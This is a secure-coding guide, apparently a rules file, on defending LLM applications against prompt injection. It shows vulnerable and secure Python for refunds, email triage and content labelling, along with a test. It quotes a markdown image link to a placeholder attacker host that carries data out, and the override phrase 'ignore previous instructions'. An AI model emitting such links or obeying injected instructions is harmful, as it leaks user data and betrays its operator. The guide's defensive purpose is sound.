---
title: LLM01 - Prevent Prompt Injection
impact: CRITICAL
impactDescription: Text the model reads can change what it does, so any content source can become a way to control your application
tags: security, llm, prompt-injection, indirect-injection, owasp-llm01
attribution: Written for Prismor
---

## LLM01: Prevent Prompt Injection

A model receives one stream of text. It has no reliable way to tell your instructions from instructions hidden in a web page, a support ticket or a PDF. No known prompt or filter fixes this completely, so plan for some injections to succeed and make sure they achieve little.

**Look for:** content from outside your team in the context, tools that act with no check outside the model, and security that depends on a sentence in the system prompt.

---

### Decide in Code, Not in the Prompt

**Vulnerable (the only control is a request to the model):**

```python
SYSTEM = "You are a support agent. Only refund orders under $50. Never break this rule."
```

**Secure (the limit holds whatever the model asks for):**

```python
def refund(session, order_id: str, cents: int) -> str:
    order = orders.get_for_customer(order_id, session.customer_id)  # the signed-in customer
    if order is None or not 0 < cents <= order.paid_cents:
        return "refused"
    if cents > 5_000:
        return queue_for_human(order, cents)
    return payments.refund(order, cents)
```

Keep the instruction in the prompt too. It helps with normal behaviour, but it is not the control.

---

### Read Untrusted Text With a Model That Can Do Nothing

Split the work. One call reads the untrusted content, has no tools and returns values from a fixed set. The part that can act sees only those values.

**Vulnerable:**

```python
agent.run(f"Handle this email: {email.body}", tools=[refund, send_email, update_account])
```

**Secure:**

```python
TOPICS = {"refund", "delivery", "account", "other"}

def triage(email) -> dict:
    raw = llm(
        system='Classify the email. Reply with JSON: {"topic": ..., "order_id": ...}',
        user=email.body,
        tools=[],  # nothing to hijack
    )
    data = json.loads(raw)
    topic = data.get("topic")
    order_id = str(data.get("order_id") or "")
    return {
        "topic": topic if topic in TOPICS else "other",
        "order_id": order_id if re.fullmatch(r"[A-Z0-9]{8}", order_id) else None,
    }
```

Free text returned by the first model, such as a summary, is still untrusted. Show it to a person, but do not feed it to a model that has tools.

---

### Mark Where Content Came From

Put untrusted text in its own message or tool result, never in the system prompt, and say what it is.

```python
messages = [
    {"role": "user", "content": question},
    {"role": "user", "content": json.dumps({"source": url, "untrusted_page_text": page_text})},
]
```

JSON encoding stops the text from closing your delimiter early. Labels lower the success rate of attacks, but they do not bring it to zero.

---

### Close the Exits

Injected instructions often try to send data out through something that looks harmless.

- **Images and links:** `![x](https://attacker.example/?d=...)` leaks data as soon as a chat window renders it. Allow images only from your own hosts.
- **Fetching:** a URL the model chose can carry data in its path. Use an allowlist.
- **Messages:** have the user confirm the recipient and the full text.

See `agentic-applications.md` for gating outbound tools once a session has read untrusted content.

---

### Filters Are for Detection

Matching phrases such as "ignore previous instructions" misses paraphrases, other languages and encoded text, and it blocks people who write about security. A trained classifier does better but still misses some attacks. Use either one to raise alerts or slow a session down, never as the reason an action is considered safe.

---

### Test It

```python
@pytest.mark.parametrize("payload", INJECTION_SAMPLES)
def test_injected_email_cannot_refund(payload):
    handle_email(make_email(body=payload))
    assert payments.refunds == []
```

Assert on what happened, not on what the model said.

---

## Key Prevention Rules

1. **Assume injection will succeed sometimes** — and limit what it can reach
2. **Enforce limits outside the model** — using the signed-in user's permissions
3. **Separate reading from acting** — the model that reads untrusted text gets no tools
4. **Pass typed values between steps** — not prose
5. **Block silent outbound paths** — images, links, fetches and messages
6. **Require approval for actions that matter** — showing the real parameters
7. **Treat every source as untrusted** — files, search results, tool output, metadata and text in images
8. **Rerun attack tests** — whenever the model, prompt or tools change

**References:**
- [OWASP LLM01:2026 Prompt Injection](https://genai.owasp.org/top-10-for-llm-applications-2026/)
- [OWASP LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html)
- [Design Patterns for Securing LLM Agents against Prompt Injections](https://arxiv.org/abs/2506.08837)
- [MITRE ATLAS](https://atlas.mitre.org/)
